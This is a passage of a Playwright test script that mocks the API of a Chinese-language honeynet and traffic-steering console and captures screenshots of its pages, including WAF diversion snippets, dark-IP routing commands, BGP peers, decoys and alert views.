    if (path === '/intel/sources') {
      const to = params.to || new Date(NOW).toISOString();
      const span = (params.window === '7d' ? 7 : 1) * 86_400_000;
      const from = new Date(Date.parse(to) - span).toISOString();
      const items = params.src_ip ? intelSources.filter((s) => s.src_ip === params.src_ip) : intelSources;
      return reply({ from, to, items });
    }

    if (path === '/steering/summary') {
      return reply({
        network_domains: 4,
        traction: { enabled_connectors: 4, kill_switch_connectors: 0, enabled_policies: 3, active_leases: 5 },
        dark_ip: { enabled_devices: 2, candidate_leases: 0, active_leases: 4, conflict_yielded_leases: 0 },
        bgp: { total_peers: 2, established_peers: 2, error_peers: 0, announced_prefixes: 4 },
        deliveries: { pending: 0, failed: 0 },
        observed_at: new Date(NOW).toISOString(),
      });
    }
    if (path === '/steering/traction/connectors') {
      return reply({ items: connectors, total: connectors.length });
    }
    if (path.includes('/steering/traction/connectors/') && path.endsWith('/snippets')) {
      return reply({
        feed_url: 'https://console.example.invalid/api/v1/integrations/waf/conn-openresty/feed?format=openresty_lua',
        trigger_url: 'https://console.example.invalid/api/v1/integrations/waf/conn-openresty/trigger',
        openresty_lua: [
          '-- OpenResty access_by_lua_block: Pull Feed + HMAC-SHA256 牵引路由',
          'local hmac = require("resty.hmac")',
          'local ts = tostring(ngx.time())',
          'local client_ip = ngx.var.remote_addr',
          'local uri = ngx.var.host .. ngx.var.request_uri',
          'if honeynet_divert_dict:get(client_ip) then',
          '  local payload = ts .. ":" .. client_ip .. ":" .. uri',
          '  local sig = hmac:new(agent_hmac_secret, hmac.ALGOS.SHA256):final(payload)',
          '  ngx.req.set_header("X-Honeynet-Traction-TS", ts)',
          '  ngx.req.set_header("X-Honeynet-Traction-WAF", "DMZ-OpenResty")',
          '  ngx.req.set_header("X-Honeynet-Traction-Sig", ngx.encode_base64(sig))',
          '  ngx.var.target_upstream = "honeynet_dmz_pot"',
          'end',
        ].join('\n'),
        nginx_map: 'geo $honeynet_divert {\n  default 0;\n  203.0.113.55 1;\n  203.0.113.104 1;\n}',
        safeline: '# SafeLine upstream diversion rule\nupstream honeynet_pot { server 192.0.2.12:18443; }',
        envoy: 'route: { cluster: honeynet_dmz_pot }',
      });
    }
    if (path === '/steering/traction/policies') {
      return reply({ items: policies, total: policies.length });
    }
    if (path === '/steering/traction/leases') {
      return reply({ items: wafLeases, total: wafLeases.length });
    }
    if (path === '/steering/dark-ip/devices') {
      return reply({ items: darkDevices, total: darkDevices.length });
    }
    if (path === '/steering/dark-ip/leases') {
      return reply({ items: darkLeases, total: darkLeases.length });
    }
    if (path === '/steering/bgp/peers') {
      return reply({ items: bgpPeers, total: bgpPeers.length });
    }
    if (path === '/steering/dark-ip/candidates:preview') {
      return reply({
        network_domain_id: PROD_DOMAIN_ID,
        cidr: '10.20.4.0/28',
        candidates: ['10.20.4.3', '10.20.4.4', '10.20.4.6', '10.20.4.7', '10.20.4.8'],
        excluded: [
          { ip: '10.20.4.1', reason: 'protected_address' },
          { ip: '10.20.4.2', reason: 'protected_address' },
          { ip: '10.20.4.5', reason: 'coverage_business_ip' },
          { ip: '10.20.4.12', reason: 'node_interface_ip' },
          { ip: '10.20.4.14', reason: 'known_active_asset' },
        ],
      });
    }
    if (path.includes('/steering/dark-ip/leases/') && path.endsWith('/commands')) {
      return reply({
        lease_id: 'lease-dark-01',
        vendor: 'huawei_vrp',
        apply_commands: [
          '# 1. 受保护关键资产旁路规则（优先匹配）',
          'acl number 3900',
          ' rule 5 permit ip destination 10.20.0.1 0',
          ' rule 6 permit ip destination 10.20.4.1 0',
          '# 2. 空闲 IP 牵引策略路由与静态黑洞下一跳',
          'ip route-static vpn-instance vrf-prod 10.20.4.200 32 10.20.4.12 tag 58900 description HONEYNET-DARKIP',
        ].join('\n'),
        rollback_commands: [
          'undo ip route-static vpn-instance vrf-prod 10.20.4.200 32 10.20.4.12',
          'undo acl number 3900',
        ].join('\n'),
        apply_digest: '7f8a9c12b4e50123456789abcdef0123456789abcdef0123456789abcdef1122',
        rollback_digest: '3c4d5e6f7a8b90123456789abcdef0123456789abcdef0123456789abcdef3344',
        protected_bypass_count: 4,
      });
    }
    if (path === '/steering/deliveries') {
      return reply({ items: [], total: 0 });
    }

    return reply({ items: [], total: 0 });
  });

  let inThirdPartyPersonaShowcase = false;
  const page = await context.newPage();
  page.setDefaultTimeout(12_000);
  page.on('pageerror', (e) => {
    if (!inThirdPartyPersonaShowcase) errors.push(`Page error: ${e.message}`);
  });

  const settle = async () => {
    await page.waitForLoadState('networkidle').catch(() => {});
    await page.evaluate(() => document.fonts?.ready);
    await page.mouse.move(0, 0);
    await page.waitForTimeout(320);
  };

  const snap = async (name) => {
    await settle();
    const outPath = join(outDir, `${name}.png`);
    const raw = await page.screenshot({ animations: 'disabled' });
    const clean = stripAncillaryPngChunks(raw);
    await writeFile(outPath, clean);
    console.log(`Captured ${name}.png (${clean.length} bytes)`);
  };

  // 1. overview
  await page.goto(`${base}/dashboard`);
  await page.getByText('1,842').first().waitFor();
  await page.getByText('WAF 牵引捕获高危 SQL 注入联合查询探测').first().waitFor();
  await snap('overview');

  // 2. steering-waf
  await page.goto(`${base}/steering?tab=waf`);
  await page.getByText('203.0.113.55').waitFor();
  await snap('steering-waf');

  // 3. steering-waf-snippets
  await page.getByRole('button', { name: /WAF 连接器/ }).click();
  await page.getByRole('button', { name: '接入代码' }).first().click();
  await page.getByText('Pull Feed 地址').waitFor();
  await page.getByText(/access_by_lua_block/).waitFor();
  await snap('steering-waf-snippets');

  // 4. steering-darkip
  await page.goto(`${base}/steering?tab=darkip`);
  await page.getByText('10.20.4.200').first().waitFor();
  await page.getByRole('button', { name: /候选空闲 IP 预览/ }).click();
  const darkipDrawer = page.locator('.arco-drawer:visible');
  await darkipDrawer.locator('.arco-select-view').first().click();
  await page.locator('.arco-select-option:visible').filter({ hasText: '生产核心 VLAN 120' }).click();
  await page.getByPlaceholder('目标网段 CIDR，如 192.0.2.0/28').fill('10.20.4.0/28');
  await page.getByRole('button', { name: '计算候选' }).click();
  await page.getByText('10.20.4.3').waitFor();
  await page.getByText('受保护关键地址').first().waitFor();
  await darkipDrawer.locator('.arco-form-item').filter({ hasText: '承接黑洞 / 监听节点' }).locator('.arco-select-view').click();
  await page.locator('.arco-select-option:visible').filter({ hasText: 'DMZ-Edge-01' }).click();
  await darkipDrawer.locator('.arco-form-item').filter({ hasText: '关联网络设备' }).locator('.arco-select-view').click();
  await page.locator('.arco-select-option:visible').filter({ hasText: 'Core-S12700-Switch' }).click();
  await darkipDrawer.locator('.arco-form-item').filter({ hasText: '绑定网卡名' }).locator('input').fill('ens192');
  await snap('steering-darkip');

  // 5. steering-pbr-commands
  await page.goto(`${base}/steering?tab=darkip`);
  await page.getByText('10.20.4.200').first().waitFor();
  await page.getByRole('button', { name: '路由与回执' }).first().click();
  await page.getByText(/ip route-static vpn-instance/).first().waitFor();
  await page.getByText(/undo ip route-static/).waitFor();
  await snap('steering-pbr-commands');

  // 6. network-domains
  await page.goto(`${base}/steering`);
  await page.getByRole('button', { name: '网络域与保护地址', exact: true }).click();
  await page.locator('.network-domains').getByText('生产核心 VLAN 120').waitFor();
  await page.locator('.network-domains').getByText('云上 VPC-East').waitFor();
  await snap('network-domains');

  // 7. coverage-scopes
  await page.goto(`${base}/dashboard?check=addresses`);
  await page.locator('.coverage-scopes').getByText('生产核心业务网段').click();
  await page.locator('.coverage-scopes').getByText('2 个实例精确绑定').waitFor();
  await page.locator('.coverage-scopes').getByText('节点所属网络域与清单不一致').waitFor();
  await snap('coverage-scopes');

  // 8. agent-health
  await page.goto(`${base}/nodes`);
  await page.locator('tr').filter({ hasText: 'DMZ-Edge-01' }).locator('.arco-table-expand-icon-cell button').click();
  await page.getByText('接入模式：中继接入').waitFor();
  await page.getByText('ens192', { exact: true }).waitFor();
  await page.getByText('18 ms').waitFor();
  await snap('agent-health');

  // 9. node-onboarding
  await page.goto(`${base}/nodes`);
  await page.locator('tr').filter({ hasText: 'DMZ-Edge-01' }).getByRole('button', { name: '安装', exact: true }).click();
  const installModal = page.locator('.arco-modal:visible');
  await installModal.getByText('macOS (Darwin)').waitFor();
  await installModal.getByText('macOS (Darwin)').click();
  await installModal.getByText(/install-agent-darwin\.sh/).waitFor();
  await snap('node-onboarding');

  // 10. pots-matrix
  await page.goto(`${base}/pots`);
  await page.getByText('财务门户 HTTPS').first().waitFor();
  await page.getByText('OT Modbus 网关').first().waitFor();
  await snap('pots-matrix');

  // 11. instances
  await page.locator('tr').filter({ hasText: '财务门户 HTTPS' }).getByRole('button', { name: '编辑' }).click();
  await page.locator('.pot-editor').getByText('业务对话').waitFor();
  await snap('instances');

  // 12. decoys
  await page.goto(`${base}/decoys`);
  await page.getByText('财务备份数据库凭据').first().waitFor();
  await page.getByRole('button', { name: '云资产与身份标记', exact: true }).click();
  await page.locator('.asset-markers').getByText('LAB-CLOUD-000108').waitFor();
  await snap('decoys');

  // 13. templates (2-Pane YAML + Live Sandboxed Preview Studio)
  await page.goto(`${base}/templates`);
  await page.getByText('enterprise-oa-portal').first().waitFor();
  await page.locator('tr').filter({ hasText: 'enterprise-oa-portal' }).getByRole('button', { name: '编辑' }).click();
  await page.locator('iframe[title="template-live-preview"]').waitFor();
  await page.getByText('实时沙箱预览', { exact: true }).waitFor();
  await page.waitForTimeout(300);
  await snap('templates');

  // 14. alerts-incidents
  await page.goto(`${base}/alerts`);
  await page.getByRole('button', { name: 'WAF 牵引捕获高危 SQL 注入联合查询探测' }).first().click();
  await page.locator('#alert-context').getByText('SOAR 自动研判编排网关').waitFor();
  await snap('alerts-incidents');

  // 15. attack-events
  await page.goto(`${base}/events?view=raw`);
  await page.getByRole('button', { name: '目标筛选' }).click();
  await page.locator('#event-target-fields').waitFor();
  await page.getByText('WAF 牵引').first().waitFor();
  await page.getByText('空闲 IP 迁移').first().waitFor();
  await snap('attack-events');

  const scrollVisibleDrawer = async (px) => {
    await page.locator('.arco-drawer:visible').last().evaluate((drawer, top) => {
      for (const el of [drawer, ...drawer.querySelectorAll('*')]) {
        if (el.scrollHeight > el.clientHeight + 20) el.scrollTop = top;
      }
    }, px);
  };

  // 16. event-evidence
  await page.goto(`${base}/events?view=raw&event_id=evt-waf-sqli-01`);
  await page.locator('.evidence-drawer').getByText('HMAC 签名校验').waitFor();
  await page.locator('.evidence-drawer').getByText(/X-Honeynet-Traction-Sig: \[REDACTED\]/).waitFor();
  await scrollVisibleDrawer(210);
  await snap('event-evidence');

  // 17. interaction-timeline
  await page.goto(`${base}/events?view=raw&event_id=evt-interact-06`);
  await page.locator('.interaction-trail').getByText('本机模型').first().waitFor();
  await page.locator('.interaction-trail').getByText('本地回退').waitFor();
  await snap('interaction-timeline');

  // 18. attack-sources
  await page.goto(`${base}/intel`);
  await page.getByText('WAF 牵引 248').waitFor();
  await page.getByText('空闲 IP 64').waitFor();
  await snap('attack-sources');

  // 19. scan-awareness
  await page.goto(`${base}/scanners`);
  await page.getByText('203.0.113.104').first().waitFor();
  await page.locator('.desktop-nav-trigger').click();
  await snap('scan-awareness');
  await page.locator('.desktop-nav-trigger').click();

  // 20. pi-review
  await page.goto(`${base}/dashboard`);
  await page.getByRole('button', { name: 'Pi 运营简报', exact: true }).click();
  await page.locator('.pi-briefing').getByText('流量牵引与网络域').waitFor();
  await page.locator('.pi-briefing').getByText('AI 交互核查').waitFor();
  await settle();
  await scrollVisibleDrawer(460);
  await snap('pi-review');

  // 21. monitor
  await page.goto(`${base}/screen`);
  await page.locator('.screen-map').getByText('203.0.113.55').waitFor();
  await page.locator('.screen-sources li').nth(6).waitFor().catch(() => {});
  await snap('monitor');

  // 22. canary-causal-graph
  await page.goto(`${base}/decoys?tab=canary`);
  await page.getByText('失陷源因果溯源图谱（Patient Zero Causal Chain）').waitFor();
  await page.getByText('203.0.113.55').first().waitFor();
  await snap('canary-causal-graph');

  // 23. artifact-vault
  await page.goto(`${base}/events?view=artifacts&event_id=evt-canary-01`);
  await page.getByText('e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855').first().waitFor();
  await page.locator('.evidence-drawer').getByText('捕获载荷与二阶段样本摘要（2）').waitFor();
  await scrollVisibleDrawer(680);
  await snap('artifact-vault');

  // 24. host-personas
  await page.goto(`${base}/pots`);
  await page.getByRole('button', { name: '主机画像编排' }).click();
  await page.locator('.persona-drawer').getByText('Linux 业务应用节点').first().waitFor();
  await page.locator('.persona-drawer').getByText('工控/OT', { exact: true }).waitFor();
  await snap('host-personas');

  // 25. steering-bgp
  await page.goto(`${base}/steering?tab=darkip`);
  await page.getByRole('button', { name: 'BGP 动态宣告' }).click();
  await page.getByText('core-rr-dmz-01').waitFor();
  await page.getByText('Established', { exact: true }).first().waitFor();
  await page.getByText('65000:666').waitFor();
  await snap('steering-bgp');

  // 26. service-preview (Services 780px Multi-Asset Sandboxed Web Persona Drawer + Clone button)
  await page.goto(`${base}/services`);
  await page.getByText('若依管理系统').first().waitFor();
  await page.locator('tr').filter({ hasText: '若依管理系统' }).getByRole('button', { name: '详情' }).click();
  await page.locator('iframe[title="web-persona-preview"]').waitFor();
  await page.getByText('生产级原始页面资源').waitFor();
  await page.getByText('静态资源: 30 项').waitFor();
  await page.getByText('派生为自定义模板').waitFor();
  await page.waitForTimeout(500);
  await snap('service-preview');

  assert.deepEqual(errors, []);

  // 27. web-persona-portal (Authentic Production Web Honeypot Portals: RuoYi & Sangfor SSL VPN side-by-side)
  inThirdPartyPersonaShowcase = true;
  await page.goto(`${base}/__web_persona_portal`);
  await page.getByText('67 套生产级高拟真 Web 蜜罐门户 · 原始响应头与静态资源零失真还原').waitFor();
  await page.waitForTimeout(650);
  await snap('web-persona-portal');

  assert.deepEqual(errors, []);
  console.log('SUCCESS: All 27 Retina 2880x1800 PNGs captured and chunk-sanitized.');
} finally {
  await browser.close();
  await server.close();
}
